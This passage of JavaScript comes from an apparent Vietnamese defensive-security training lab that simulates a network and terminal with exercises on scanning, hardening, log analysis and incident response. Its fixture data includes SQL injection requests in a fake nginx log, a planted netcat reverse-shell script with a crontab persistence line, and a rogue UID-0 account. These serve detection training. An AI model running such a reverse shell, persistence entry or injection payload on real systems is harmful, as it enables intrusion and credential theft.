    ['192.0.2.66', 'GET /xmlrpc.php', 404, 162, nk], ['192.0.2.66', 'GET /cgi-bin/test.cgi', 404, 162, nk], ['198.51.100.200', 'GET /products?id=7', 200, 3290, sq], ['198.51.100.200', "GET /products?id=7%27", 500, 0, sq],
    ['10.0.10.14', 'GET /products?id=5', 200, 3302, ua], ['198.51.100.200', 'GET /products?id=7%20UNION%20SELECT%20null,version()--', 200, 3354, sq],
    ['198.51.100.200', 'GET /products?id=7%20UNION%20SELECT%20username,password%20FROM%20users--', 200, 4810, sq], ['10.0.10.31', 'GET /css/site.css', 200, 2210, ua]];
  return L.map((x, i) => `${x[0]} - - [12/Nov/2025:10:${String(2 + i).padStart(2, '0')}:${String(i * 7 % 60).padStart(2, '0')} +0700] "${x[1]} HTTP/1.1" ${x[2]} ${x[3]} "-" "${x[4]}"`).join('\n') + '\n';
}
const HOSTS = [
  { ip: '10.0.10.1', name: 'gw-fw.corp.local', ports: [[22, 'ssh', 'OpenSSH 9.3'], [443, 'ssl/http', 'nginx (firewall web console)']] },
  { ip: '10.0.10.5', name: 'jump01.corp.local', local: true },
  { ip: '10.0.10.20', name: 'web01.corp.local', ports: [[22, 'ssh', 'OpenSSH 8.9p1 Ubuntu'], [80, 'http', 'nginx 1.18.0'], [443, 'ssl/http', 'nginx 1.18.0']] },
  { ip: '10.0.10.25', name: 'files01.corp.local', ports: [[21, 'ftp', 'vsftpd 2.3.4'], [23, 'telnet', 'Linux telnetd'], [445, 'microsoft-ds', 'Samba smbd 4.6.2'], [8080, 'http', 'Jetty 9.4.x']] },
  { ip: '10.0.10.30', name: 'db01.corp.local', ports: [[22, 'ssh', 'OpenSSH 8.2p1 Ubuntu'], [3306, 'mysql', 'MySQL 5.7.33']] },
  { ip: '10.0.10.77', name: '', ports: [[4444, 'unknown', '']] }
];
const SVC = { ssh: [22, 'sshd', '0.0.0.0'], telnet: [23, 'inetd', '0.0.0.0'], nginx: [80, 'nginx', '0.0.0.0'], mysql: [3306, 'mysqld', '0.0.0.0'], cups: [631, 'cupsd', '127.0.0.1'] };
const SVCNAME = { ssh: 'ssh', sshd: 'ssh', telnet: 'telnet', 'telnet.socket': 'telnet', inetd: 'telnet', nginx: 'nginx', mysql: 'mysql', mysqld: 'mysql', cups: 'cups', cupsd: 'cups' };
function newTerm() {
  return { cwd: HOME, hist: [], hi: 0, out: [{ c: 'sys', t: 'Mạng lab giả lập 10.0.10.0/24. Bạn là analyst trên jump01. Gõ help để xem lệnh. Mọi thứ ở đây là mô phỏng, không có gì chạm tới mạng thật.' }],
    killed: false, locked: [], fw: { on: false, def: 'allow', rules: [] }, svc: { ssh: { a: 1, e: 1 }, telnet: { a: 1, e: 1 }, nginx: { a: 1, e: 1 }, mysql: { a: 1, e: 1 }, cups: { a: 1, e: 1 } }, sshDirty: false, sshOk: false,
    fs: { [HOME + '/readme.txt']: 'Ghi chu ca truc:\n- Quet mang 10.0.10.0/24 truoc khi ban giao.\n- Kiem tra /var/log/auth.log, dem qua co canh bao SSH.\n- jump01 con bat telnet, can tat.\n',
      [HOME + '/.backup/note.txt']: 'Synt: RQH{yrnfg_cevivyrtr}\n',
      '/etc/hosts': '127.0.0.1 localhost\n10.0.10.1 gw-fw\n10.0.10.5 jump01\n10.0.10.20 web01\n10.0.10.25 files01\n10.0.10.30 db01\n',
      '/etc/passwd': 'root:x:0:0:root:/root:/bin/bash\nwww-data:x:33:33:www-data:/var/www:/usr/sbin/nologin\nanalyst:x:1000:1000::/home/analyst:/bin/bash\ndeploy:x:1001:1001::/home/deploy:/bin/bash\nmysql:x:112:118::/nonexistent:/bin/false\nsysbackup:x:0:0:System Backup:/var/backups:/bin/bash\n',
      '/etc/group': 'root:x:0:\nadm:x:4:analyst\nsudo:x:27:analyst,sysbackup\nwww-data:x:33:\ndeploy:x:1001:\n',
      '/etc/crontab': 'SHELL=/bin/sh\nPATH=/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin\n17 *  * * *  root    cd / && run-parts --report /etc/cron.hourly\n25 6  * * *  root    test -x /usr/sbin/anacron || run-parts --report /etc/cron.daily\n*/5 * * * *  deploy  /tmp/.kworkerd -c 10.0.10.77:4444 >/dev/null 2>&1\n',
      '/tmp/.kworkerd': '#!/bin/sh\n# build: RURVe3BlcnNpc3RlbmNlX2h1bnRlcn0=\nwhile true; do nc 10.0.10.77 4444 -e /bin/sh; sleep 300; done\n',
      '/var/log/nginx/access.log': mkNginx(),
      '/etc/ssh/sshd_config': 'Port 22\nProtocol 2\nPermitRootLogin yes\nPasswordAuthentication yes\nMaxAuthTries 6\nX11Forwarding no\n',
      '/var/log/auth.log': mkAuth(),
      '/var/log/syslog': 'Nov 12 00:00:01 jump01 CRON[1811]: (root) CMD (logrotate)\nNov 12 02:31:50 jump01 kernel: [UFW AUDIT] IN=eth0 SRC=203.0.113.77 DST=10.0.10.5 PROTO=TCP DPT=22\n' } };
}
let T = newTerm();
const LABS = [
  { t: 'Bài 1. Khảo sát mạng', d: 'Tìm xem mạng có những máy nào và chúng mở dịch vụ gì.', tasks: [
    { id: 'l1a', t: 'Xem địa chỉ IP của máy bạn', h: 'ip a', ck: x => /^(ip\s+a(ddr)?|ifconfig)\b/.test(x.cmd) },
    { id: 'l1b', t: 'Tìm các máy đang bật trong 10.0.10.0/24 (ping scan)', h: 'nmap -sn 10.0.10.0/24', ck: x => /^nmap\b/.test(x.cmd) && /-sn\b/.test(x.cmd) && x.cmd.includes('10.0.10.0/24') },
    { id: 'l1c', t: 'Dò phiên bản dịch vụ trên files01 (10.0.10.25)', h: 'nmap -sV 10.0.10.25', ck: x => /^nmap\b/.test(x.cmd) && /-(sV|A)\b/.test(x.cmd) && /10\.0\.10\.25|files01/.test(x.cmd) },
    { id: 'l1d', t: 'Tìm mọi máy còn mở Telnet (cổng 23) trong mạng', h: 'nmap -p 23 10.0.10.0/24', ck: x => /^nmap\b/.test(x.cmd) && /-p\s*\S*\b23\b/.test(x.cmd) && x.cmd.includes('10.0.10.0/24') }] },
  { t: 'Bài 2. Hardening Linux', d: 'Giảm attack surface của chính máy jump01.', tasks: [
    { id: 'l2a', t: 'Liệt kê các cổng đang lắng nghe', h: 'ss -tulpn', ck: x => /^(ss|netstat)\b.*-\w*l/.test(x.cmd) },
    { id: 'l2b', t: 'Dừng và vô hiệu hóa dịch vụ telnet', h: 'sudo systemctl stop telnet rồi sudo systemctl disable telnet', ck: () => !T.svc.telnet.a && !T.svc.telnet.e },
    { id: 'l2c', t: 'Cấm root đăng nhập SSH, rồi khởi động lại ssh', h: "sudo sed -i 's/PermitRootLogin yes/PermitRootLogin no/' /etc/ssh/sshd_config rồi sudo systemctl restart ssh", ck: () => T.sshOk },
    { id: 'l2d', t: 'Bật ufw: mặc định chặn chiều vào, chỉ cho phép SSH', h: 'sudo ufw default deny incoming, sudo ufw allow 22/tcp, sudo ufw enable', ck: () => T.fw.on && T.fw.def === 'deny' && T.fw.rules.some(r => r.act === 'allow' && r.port === '22') }] },
  { t: 'Bài 3. Phân tích log', d: 'Đêm qua có cảnh báo SSH. Tìm hiểu chuyện gì đã xảy ra.', tasks: [
    { id: 'l3a', t: 'Đếm số lần đăng nhập SSH thất bại trong auth.log', h: 'grep "Failed password" /var/log/auth.log | wc -l', ck: x => /Failed/.test(x.cmd) && /auth\.log/.test(x.cmd) && x.out.trim() === String((T.fs['/var/log/auth.log'].match(/Failed password/g) || []).length) },
    { id: 'l3b', t: 'Thống kê số lần thất bại theo từng IP nguồn', h: "grep \"Failed password\" /var/log/auth.log | awk '{print $11}' | sort | uniq -c", ck: x => /uniq/.test(x.cmd) && /203\.0\.113\.77/.test(x.out) && /198\.51\.100\.23/.test(x.out) },
    { id: 'l3c', t: 'Kiểm tra kẻ tấn công có đăng nhập thành công không', h: 'grep "Accepted" /var/log/auth.log', ck: x => /^grep\b/.test(x.cmd) && /Accepted/.test(x.cmd) && /auth\.log/.test(x.cmd) },
    { id: 'l3d', t: 'Chặn IP tấn công bằng ufw', h: 'sudo ufw deny from 203.0.113.77', ck: () => T.fw.rules.some(r => r.act === 'deny' && r.from === '203.0.113.77') }] },
  { t: 'Bài 4. Điều tra web server', d: 'Web có dấu hiệu bị dò quét. Log nginx nằm ở /var/log/nginx/access.log.', tasks: [
    { id: 'l4a', t: 'Xem 5 dòng cuối của access log', h: 'tail -n 5 /var/log/nginx/access.log', ck: x => /^(tail|head)\b/.test(x.cmd) && /nginx\/access\.log/.test(x.cmd) },
    { id: 'l4b', t: 'Đếm số request trả về lỗi 404', h: 'grep -c " 404 " /var/log/nginx/access.log', ck: x => /404/.test(x.cmd) && /access\.log/.test(x.cmd) && x.out.trim().split(/\s+/)[0] === String((T.fs['/var/log/nginx/access.log'].match(/" 404 /g) || []).length) },
    { id: 'l4c', t: 'Tìm IP gửi nhiều request nhất', h: "awk '{print $1}' /var/log/nginx/access.log | sort | uniq -c | sort -nr", ck: x => /uniq\s+-c/.test(x.cmd) && /access\.log/.test(x.cmd) && /192\.0\.2\.66/.test(x.out) },
    { id: 'l4d', t: 'Tìm request có dấu hiệu SQL injection', h: 'grep -i "union" /var/log/nginx/access.log', ck: x => /^grep\b/.test(x.cmd) && /union|select|%27/i.test(x.cmd) && /UNION/.test(x.out) }] },
  { t: 'Bài 5. Tài khoản và đặc quyền', d: 'Kiểm tra xem có ai tự tạo tài khoản quyền cao trên jump01 không.', tasks: [
    { id: 'l5a', t: 'Tìm tài khoản có UID 0 ngoài root', h: 'grep ":x:0:" /etc/passwd', ck: x => /^grep\b/.test(x.cmd) && /passwd/.test(x.cmd) && /sysbackup/.test(x.out) && !/analyst/.test(x.out) },
    { id: 'l5b', t: 'Xem ai thuộc nhóm sudo', h: 'grep sudo /etc/group', ck: x => /^(grep|cat)\b/.test(x.cmd) && /\/etc\/group/.test(x.cmd) && /sudo:x:27:.*sysbackup/.test(x.out) },
    { id: 'l5c', t: 'Liệt kê tài khoản đăng nhập được (có shell bash)', h: 'grep "/bin/bash" /etc/passwd', ck: x => /^grep\b/.test(x.cmd) && /passwd/.test(x.cmd) && /analyst/.test(x.out) && /sysbackup/.test(x.out) && !/nologin|\/bin\/false/.test(x.out) },
    { id: 'l5d', t: 'Khóa tài khoản lạ', h: 'sudo usermod -L sysbackup', ck: () => T.locked.includes('sysbackup') }] },
  { t: 'Bài 6. Ứng phó: máy bị cài mã độc', d: 'IDS báo jump01 liên lạc với máy lạ. Tìm, diệt và gỡ tận gốc.', tasks: [
    { id: 'l6a', t: 'Tìm kết nối đang thiết lập tới máy lạ', h: 'ss -tnp', ck: x => /^(ss|netstat)\b/.test(x.cmd) && /4444/.test(x.out) },
    { id: 'l6b', t: 'Tìm tiến trình đáng ngờ', h: 'ps aux', ck: x => /^ps\b/.test(x.cmd) && /kworkerd/.test(x.out) },
    { id: 'l6c', t: 'Dừng tiến trình độc hại', h: 'sudo kill -9 4242', ck: () => T.killed },
    { id: 'l6d', t: 'Gỡ dòng crontab chạy lại mã độc', h: "cat /etc/crontab rồi sudo sed -i '/kworkerd/d' /etc/crontab", ck: () => !/kworkerd/.test(T.fs['/etc/crontab']) }] }
];
function tok(s) { const o = []; let c = '', q = null, h = false; for (const ch of s) { if (q) { if (ch === q) q = null; else c += ch; } else if (ch === '"' || ch === "'") { q = ch; h = true; } else if (/\s/.test(ch)) { if (c || h) { o.push(c); c = ''; h = false; } } else c += ch; } if (c || h) o.push(c); return o; }
function splitPipe(s) { const p = []; let c = '', q = null; for (const ch of s) { if (q) { if (ch === q) q = null; c += ch; } else if (ch === '"' || ch === "'") { q = ch; c += ch; } else if (ch === '|') { p.push(c); c = ''; } else c += ch; } p.push(c); return p; }
const np = p => { if (p === '~' || p.startsWith('~/')) p = HOME + p.slice(1); if (!p.startsWith('/')) p = T.cwd + '/' + p; const st = []; for (const s of p.split('/')) { if (!s || s === '.') continue; if (s === '..') st.pop(); else st.push(s); } return '/' + st.join('/'); };
const isDir = p => p === '/' || Object.keys(T.fs).some(f => f.startsWith(p + '/'));
const rd = p => { const f = np(p); if (f in T.fs) return T.fs[f]; throw new Error(isDir(f) ? p + ': Is a directory' : p + ': No such file or directory'); };
const lines = s => { const a = s.split('\n'); if (a[a.length - 1] === '') a.pop(); return a; };
const rx = p => { try { return new RegExp(p); } catch (e) { return new RegExp(p.replace(/[.*+?^${}()|[\]\\]/g, '\\$&')); } };
function findHosts(t) { if (/^10\.0\.10\.0\/24$/.test(t)) return HOSTS; const s = t.replace(/\.corp\.local$/, ''); return HOSTS.filter(h => h.ip === t || h.name.split('.')[0] === s || (s === 'localhost' && h.local)); }
const localPorts = () => Object.keys(SVC).filter(k => T.svc[k].a && SVC[k][2] === '0.0.0.0').map(k => [SVC[k][0], k === 'nginx' ? 'http' : k, { ssh: 'OpenSSH 8.9p1 Ubuntu', telnet: 'Linux telnetd', nginx: 'nginx 1.18.0', mysql: 'MySQL 8.0.36' }[k]]);
const portsOf = h => h.local ? localPorts() : h.ports;
function num(a, d) { for (let k = 0; k < a.length; k++) { if (a[k] === '-n') return parseInt(a[k + 1]) || d; const m = /^-n?(\d+)$/.exec(a[k]); if (m) return parseInt(m[1]); } return d; }
const CMD = {
  help: () => 'Lệnh có sẵn:\n  ip a, ifconfig, hostname, whoami, id, uname -a, date, history, clear\n  ls [-la] [đường dẫn], cd, pwd, cat, head, tail, grep [-i -c -v], wc -l, sort [-n -r], uniq [-c]\n  awk \'{print $N}\', cut -d" " -fN, echo, base64 [-d], tr (ROT13), sed -i \'s/a/b/\' FILE\n  ping HOST, nmap [-sn | -sV | -p CỔNG] ĐÍCH, curl URL\n  ss -tulpn (cổng nghe), ss -tnp (kết nối), ps aux, kill [-9] PID, pkill TÊN\n  systemctl status|stop|start|restart|enable|disable DỊCH_VỤ, usermod -L USER, passwd -l USER\n  sed -i \'/MẪU/d\' FILE (xóa dòng)\n  ufw status | enable | default deny incoming | allow 22/tcp | deny from IP\nNối lệnh bằng |, thêm sudo ở đầu khi cần. Mũi tên lên để gọi lại lệnh cũ.',
  whoami: () => 'analyst', id: () => 'uid=1000(analyst) gid=1000(analyst) groups=1000(analyst),27(sudo)', hostname: () => 'jump01', pwd: () => T.cwd,
  uname: () => 'Linux jump01 5.15.0-91-generic #101-Ubuntu SMP x86_64 GNU/Linux', date: () => 'Wed Nov 12 08:14:02 +07 2025',
  history: () => T.hist.map((h, i) => String(i + 1).padStart(4) + '  ' + h).join('\n'),
  echo: a => a.join(' '),
  ip: a => { if (!/^a/.test(a[0] || '')) throw new Error('Usage: ip a'); return '1: lo: <LOOPBACK,UP> mtu 65536\n    inet 127.0.0.1/8 scope host lo\n2: eth0: <BROADCAST,MULTICAST,UP> mtu 1500\n    link/ether 52:54:00:a1:0c:05\n    inet 10.0.10.5/24 brd 10.0.10.255 scope global eth0'; },
  ifconfig: () => 'eth0: flags=4163<UP,BROADCAST,RUNNING,MULTICAST>  mtu 1500\n        inet 10.0.10.5  netmask 255.255.255.0  broadcast 10.0.10.255\n        ether 52:54:00:a1:0c:05',
  cd: a => { const p = np(a[0] || '~'); if (!isDir(p)) throw new Error('cd: ' + a[0] + ': No such file or directory'); T.cwd = p; return ''; },
  ls: a => { const fl = a.filter(x => x[0] === '-').join(''), t = a.filter(x => x[0] !== '-')[0], p = np(t || '.');
    if (p in T.fs) return t; if (!isDir(p)) throw new Error("ls: cannot access '" + t + "': No such file or directory");
    const pre = p === '/' ? '/' : p + '/', set = {}; Object.keys(T.fs).forEach(f => { if (f.startsWith(pre)) { const r = f.slice(pre.length).split('/'); set[r[0]] = r.length > 1; } });
    let n = Object.keys(set).sort(); if (!/a/.test(fl)) n = n.filter(x => x[0] !== '.');
    return /l/.test(fl) ? n.map(x => (set[x] ? 'drwxr-xr-x' : '-rw-r--r--') + ' analyst analyst ' + (set[x] ? '4096' : String((T.fs[pre + x] || '').length).padStart(4)) + ' Nov 12 ' + x + (set[x] ? '/' : '')).join('\n') : n.map(x => x + (set[x] ? '/' : '')).join('  '); },
  cat: (a, i) => a.length ? a.map(rd).join('') : i,
  head: (a, i) => { const n = num(a, 10), f = a.filter(x => x[0] !== '-' && !/^\d+$/.test(x))[0]; return lines(f ? rd(f) : i).slice(0, n).join('\n'); },
  tail: (a, i) => { const n = num(a, 10), f = a.filter(x => x[0] !== '-' && !/^\d+$/.test(x))[0]; return lines(f ? rd(f) : i).slice(-n).join('\n'); },
  grep: (a, i) => { const fl = a.filter(x => x[0] === '-').join(''), r = a.filter(x => x[0] !== '-'); if (!r.length) throw new Error('usage: grep [-i -c -v] MẪU [FILE]');
    const re = new RegExp(rx(r[0]).source, /i/.test(fl) ? 'i' : ''), src = r[1] ? r.slice(1).map(rd).join('') : i, m = lines(src).filter(l => re.test(l) !== /v/.test(fl));
    return /c/.test(fl) ? String(m.length) : m.join('\n'); },
  wc: (a, i) => { const f = a.filter(x => x[0] !== '-')[0], s = f ? rd(f) : i, n = lines(s).length; return a.includes('-l') ? String(n) + (f ? ' ' + f : '') : `${n} ${s.split(/\s+/).filter(Boolean).length} ${s.length}`; },
  sort: (a, i) => { const fl = a.join(''), l = lines(i); l.sort(/n/.test(fl) ? (x, y) => parseFloat(x) - parseFloat(y) : undefined); if (/r/.test(fl)) l.reverse(); return l.join('\n'); },
  uniq: (a, i) => { const o = []; lines(i).forEach(l => { if (o.length && o[o.length - 1][0] === l) o[o.length - 1][1]++; else o.push([l, 1]); }); return o.map(x => a.includes('-c') ? String(x[1]).padStart(7) + ' ' + x[0] : x[0]).join('\n'); },
  awk: (a, i) => { const m = /\{\s*print\s+(.+?)\s*\}/.exec(a[0] || ''); if (!m) throw new Error("awk: bản mô phỏng chỉ hỗ trợ dạng '{print $N}'"); const ix = m[1].split(/\s*,\s*/).map(x => parseInt(x.replace('$', '')));
    const f = a[1] ? rd(a[1]) : i; return lines(f).map(l => { const p = l.trim().split(/\s+/); return ix.map(n => n === 0 ? l : (p[n - 1] || '')).join(' '); }).join('\n'); },
  cut: (a, i) => { let d = '\t', f = 1; a.forEach((x, k) => { if (x.startsWith('-d')) d = x.length > 2 ? x.slice(2) : a[k + 1]; if (x.startsWith('-f')) f = parseInt(x.length > 2 ? x.slice(2) : a[k + 1]); }); return lines(i).map(l => l.split(d)[f - 1] || '').join('\n'); },
  base64: (a, i) => { const s = i.trim(); try { return a.some(x => /^-(d|-decode)$/.test(x)) ? atob(s) : btoa(s); } catch (e) { throw new Error('base64: invalid input'); } },
  tr: (a, i) => { if (a[0] === 'A-Za-z' && a[1] === 'N-ZA-Mn-za-m') return i.replace(/[a-z]/gi, c => String.fromCharCode((c <= 'Z' ? 90 : 122) >= (c = c.charCodeAt(0) + 13) ? c : c - 26)); throw new Error("tr: bản mô phỏng chỉ hỗ trợ ROT13: tr 'A-Za-z' 'N-ZA-Mn-za-m'"); },
  sed: a => { const r = a.filter(x => x !== '-i'), dm = /^\/(.+)\/d$/.exec(r[0] || '');
    if (dm && r[1]) { const f = np(r[1]); rd(r[1]); const re = rx(dm[1]); T.fs[f] = lines(T.fs[f]).filter(l => !re.test(l)).join('\n') + '\n'; if (f === '/etc/ssh/sshd_config') { T.sshDirty = true; T.sshOk = false; } return ''; }
    const m = /^s(.)(.*?)\1(.*?)\1(g?)$/.exec(r[0] || ''); if (!m || !r[1]) throw new Error("usage: sed -i 's/CŨ/MỚI/' FILE  hoặc  sed -i '/MẪU/d' FILE"); const f = np(r[1]); rd(r[1]);
    T.fs[f] = T.fs[f].replace(new RegExp(rx(m[2]).source, m[4] ? 'g' : ''), m[3]); if (f === '/etc/ssh/sshd_config') { T.sshDirty = true; T.sshOk = false; } return ''; },
  ping: a => { const t = a.filter(x => x[0] !== '-' && !/^\d+$/.test(x))[0], h = t && findHosts(t)[0]; if (!t) throw new Error('usage: ping HOST');
    if (!h) return `PING ${t}: 4 packets transmitted, 0 received, 100% packet loss`; return [1, 2, 3, 4].map(n => `64 bytes from ${h.ip}: icmp_seq=${n} ttl=64 time=0.${3 + n}1 ms`).join('\n') + `\n--- ${h.ip} ping statistics ---\n4 packets transmitted, 4 received, 0% packet loss`; },
  nmap: a => { let ports = null; const fl = []; let tg = null; for (let k = 0; k < a.length; k++) { const x = a[k]; if (x === '-p') ports = a[++k]; else if (/^-p\d/.test(x)) ports = x.slice(2); else if (x[0] === '-') fl.push(x); else tg = x; }
    if (!tg) throw new Error('usage: nmap [-sn | -sV | -p CỔNG] ĐÍCH'); const hs = findHosts(tg), sn = fl.includes('-sn'), sv = fl.includes('-sV') || fl.includes('-A');
    let want = null; if (ports) want = ports.split(',').flatMap(p => { const r = p.split('-').map(Number); if (r.length === 2) { const o = []; for (let n = r[0]; n <= r[1] && o.length < 1024; n++) o.push(n); return o; } return [r[0]]; });
    const o = ['Starting Nmap 7.94 ( https://nmap.org )'];
    hs.forEach(h => { o.push(`Nmap scan report for ${h.name ? h.name + ' (' + h.ip + ')' : h.ip}`, 'Host is up (0.00041s latency).'); if (sn) return;
      const ps = portsOf(h); let rows = want ? want.map(n => { const f = ps.find(p => p[0] === n); return f ? [n, 'open', f[1], f[2]] : [n, 'closed', '', '']; }) : ps.map(p => [p[0], 'open', p[1], p[2]]);
      if (want && rows.length > 12) rows = rows.filter(r => r[1] === 'open');
      if (!rows.length) { o.push('All scanned ports are closed', ''); return; }
      o.push('PORT      STATE  SERVICE' + (sv ? '        VERSION' : '')); rows.forEach(r => o.push((r[0] + '/tcp').padEnd(10) + r[1].padEnd(7) + (r[2] || '').padEnd(15) + (sv ? r[3] : ''))); o.push(''); });
    o.push(`Nmap done: ${tg.includes('/') ? 256 : 1} IP address${tg.includes('/') ? 'es' : ''} (${hs.length} host${hs.length === 1 ? '' : 's'} up) scanned in ${(1.2 + hs.length * 0.9).toFixed(2)} seconds`); return o.join('\n'); },
  curl: a => { const u = a.filter(x => x[0] !== '-')[0]; if (!u) throw new Error('usage: curl URL'); const m = /^(?:https?:\/\/)?([^:\/]+)(?::(\d+))?/.exec(u), h = findHosts(m[1])[0], port = Number(m[2] || (u.startsWith('https') ? 443 : 80));
    const p = h && portsOf(h).find(x => x[0] === port); if (!p) throw new Error(`curl: (7) Failed to connect to ${m[1]} port ${port}: Connection refused`);
    if (h.ip === '10.0.10.25' && port === 8080) return '<html><head><title>files01 backup console</title></head>\n<body><h1>Internal backup console</h1>\n' + atob('PCEtLSBmbGFnOiBFRFV7YmFubmVyX2dyYWJiaW5nfSAtLT4=') + '\n</body></html>';
    if (!/http/.test(p[1])) throw new Error('curl: (1) Received a non-HTTP response'); return `<html><head><title>${h.name || h.ip}</title></head><body>It works.</body></html>`; },
  ss: (a = []) => { const fl = a.filter(x => x[0] === '-').join(''), lis = /l/.test(fl), all = /a/.test(fl), o = ['Netid State   Local Address:Port    Peer Address:Port     Process'];
    if (lis || all) { if (!/t/.test(fl) || /u/.test(fl)) o.push('udp   UNCONN  0.0.0.0:68            0.0.0.0:*             users:(("dhclient",pid=612))'); Object.keys(SVC).forEach((k, n) => { if (T.svc[k].a) o.push('tcp   LISTEN  ' + (SVC[k][2] + ':' + SVC[k][0]).padEnd(22) + '0.0.0.0:*'.padEnd(22) + `users:(("${SVC[k][1]}",pid=${700 + n * 41}))`); }); }
    if (!lis) { if (T.svc.ssh.a) o.push('tcp   ESTAB   10.0.10.5:22          10.0.99.12:50844      users:(("sshd",pid=3120))'); if (!T.killed) o.push('tcp   ESTAB   10.0.10.5:51544       10.0.10.77:4444       users:(("kworkerd",pid=4242))'); }
    return o.join('\n'); },
  netstat: a => CMD.ss(a),
  ps: () => { const o = ['USER         PID %CPU %MEM COMMAND', 'root           1  0.0  0.1 /sbin/init', 'root         612  0.0  0.0 dhclient eth0'];
    Object.keys(SVC).forEach((k, n) => { if (T.svc[k].a) o.push((k === 'nginx' ? 'www-data' : k === 'mysql' ? 'mysql' : 'root').padEnd(9) + String(700 + n * 41).padStart(7) + '  0.1  0.6 ' + (k === 'nginx' ? 'nginx: worker process' : '/usr/sbin/' + SVC[k][1])); });
    o.push('root        3120  0.0  0.1 sshd: analyst [priv]', 'analyst     3121  0.0  0.1 -bash'); if (!T.killed) o.push('deploy      4242 38.5  0.4 /tmp/.kworkerd -c 10.0.10.77:4444'); o.push('analyst     5810  0.0  0.0 ps aux'); return o.join('\n'); },
  kill: a => { const pid = a.filter(x => !/^-/.test(x))[0]; if (!pid) throw new Error('usage: kill [-9] PID');
    if (pid === '4242') { if (T.killed) throw new Error('kill: (4242) - No such process'); T.killed = true; return ''; }
    if (['1', '612', '3120', '3121'].includes(pid) || /^7\d\d$|^8\d\d$/.test(pid)) return 'Bản mô phỏng bỏ qua: đây là tiến trình hệ thống, dừng nó sẽ làm gián đoạn dịch vụ.';
    throw new Error(`kill: (${pid}) - No such process`); },
  pkill: a => { const n = a.filter(x => !/^-/.test(x))[0] || ''; if (n && 'kworkerd'.includes(n.replace(/^.*\//, '').replace(/^\./, '')) && n.length >= 3 && !T.killed) { T.killed = true; return ''; } return ''; },
  killall: a => CMD.pkill(a),
  usermod: a => { if (!a.includes('-L')) throw new Error('bản mô phỏng chỉ hỗ trợ: usermod -L USER (khóa tài khoản)'); const u = a.filter(x => x[0] !== '-')[0]; if (!u || !new RegExp('^' + u + ':', 'm').test(T.fs['/etc/passwd'])) throw new Error(`usermod: user '${u || ''}' does not exist`); if (!T.locked.includes(u)) T.locked.push(u); return ''; },
  passwd: a => { if (!a.includes('-l')) throw new Error('bản mô phỏng chỉ hỗ trợ: passwd -l USER (khóa mật khẩu)'); CMD.usermod(['-L'].concat(a.filter(x => x[0] !== '-'))); return 'passwd: password expiry information changed.'; },
  systemctl: a => { const act = a[0], k = SVCNAME[(a[1] || '').replace(/\.service$/, '')]; if (!act || !k) throw new Error(a[1] ? `Unit ${a[1]}.service could not be found.` : 'usage: systemctl status|stop|start|restart|enable|disable DỊCH_VỤ'); const s = T.svc[k];
    if (act === 'status') return `● ${k}.service\n     Loaded: loaded (${s.e ? 'enabled' : 'disabled'})\n     Active: ${s.a ? 'active (running)' : 'inactive (dead)'}`;
    if (act === 'stop') s.a = 0; else if (act === 'start') s.a = 1; else if (act === 'enable') s.e = 1; else if (act === 'disable') s.e = 0;
    else if (act === 'restart' || act === 'reload') { s.a = 1; if (k === 'ssh') { T.sshDirty = false; T.sshOk = /^\s*PermitRootLogin\s+no\b/m.test(T.fs['/etc/ssh/sshd_config']); } }
    else throw new Error('Unknown operation ' + act); return ''; },
  ufw: a => { const f = T.fw, c = a[0];
    if (c === 'status') return f.on ? 'Status: active\nDefault: ' + f.def + ' (incoming), allow (outgoing)\n\nTo                 Action   From\n' + (f.rules.map(r => (r.port || 'Anywhere').padEnd(19) + r.act.toUpperCase().padEnd(9) + (r.from || 'Anywhere')).join('\n') || '(chưa có luật)') : 'Status: inactive';
    if (c === 'enable') { f.on = true; return 'Firewall is active and enabled on system startup'; }
    if (c === 'disable') { f.on = false; return 'Firewall stopped and disabled on system startup'; }
    if (c === 'default') { if (!/^(deny|allow|reject)$/.test(a[1] || '')) throw new Error('usage: ufw default deny|allow incoming'); if (a[2] !== 'outgoing') f.def = a[1] === 'allow' ? 'allow' : 'deny'; return `Default ${a[2] || 'incoming'} policy changed to '${a[1]}'`; }
    if (c === 'allow' || c === 'deny') { const r = { act: c, port: '', from: '' }; const fi = a.indexOf('from'), pi = a.indexOf('port'); if (fi > 0) r.from = a[fi + 1] || ''; if (pi > 0) r.port = String(a[pi + 1] || '').split('/')[0];
      if (fi < 0 && a[1]) r.port = ({ ssh: '22', http: '80', https: '443', telnet: '23' })[a[1]] || a[1].split('/')[0]; if (r.from === 'any') r.from = '';
      if (!r.port && !r.from) throw new Error('usage: ufw allow 22/tcp | ufw deny from IP'); f.rules.push(r); return 'Rule added'; }
    throw new Error('usage: ufw status | enable | default deny incoming | allow 22/tcp | deny from IP'); }
};
function runCmd(line) {
  line = line.trim(); if (!line) return; T.hist.push(line); T.hi = T.hist.length;
  T.out.push({ c: 'cmd', t: 'analyst@jump01:' + T.cwd.replace(HOME, '~') + '$ ' + line });
  if (line === 'clear') { T.out = []; return render(); }
  let out = '', err = false;
  try { for (const seg of splitPipe(line)) { const a = tok(seg.trim()); if (a[0] === 'sudo') a.shift(); const c = a.shift(); if (!c) throw new Error('lệnh trống');
    if (!Object.prototype.hasOwnProperty.call(CMD, c)) throw new Error(c + ': command not found. Gõ help để xem các lệnh được mô phỏng.');
    out = CMD[c](a, out) || ''; } } catch (e) { out = e.message; err = true; }
  if (out) T.out.push({ c: err ? 'err' : '', t: out.replace(/\n$/, '') });
  if (!err) { const x = { cmd: line.replace(/^sudo\s+/, ''), out }, done = labDone();
    LABS.forEach(l => l.tasks.forEach(k => { if (!done.has(k.id)) { let ok = false; try { ok = k.ck(x); } catch (e) {} if (ok) { done.add(k.id); if (D.labp) D.labp.lab.push(k.id); T.out.push({ c: 'sys', t: '✓ Hoàn thành: ' + k.t + ' (+50 XP)' }); api('lab', { task: k.id }).then(r => { D.labp = { lab: r.lab, total: r.total }; delete D.board; if ((curCourse() || {}).kind === 'defense') refreshOv(); else render(); }).catch(e => toast(e.message)); } } })); }
  if (T.sshDirty && /sshd_config/.test(line)) T.out.push({ c: 'sys', t: 'Nhớ khởi động lại ssh để cấu hình có hiệu lực.' });
  if (T.out.length > 400) T.out = T.out.slice(-400);
  render(); const i = $('#term-in'); if (i) i.focus();
}
function vLab() {
  if (!need('labp', loadLab)) return skeleton('Lab terminal'); const done = labDone();
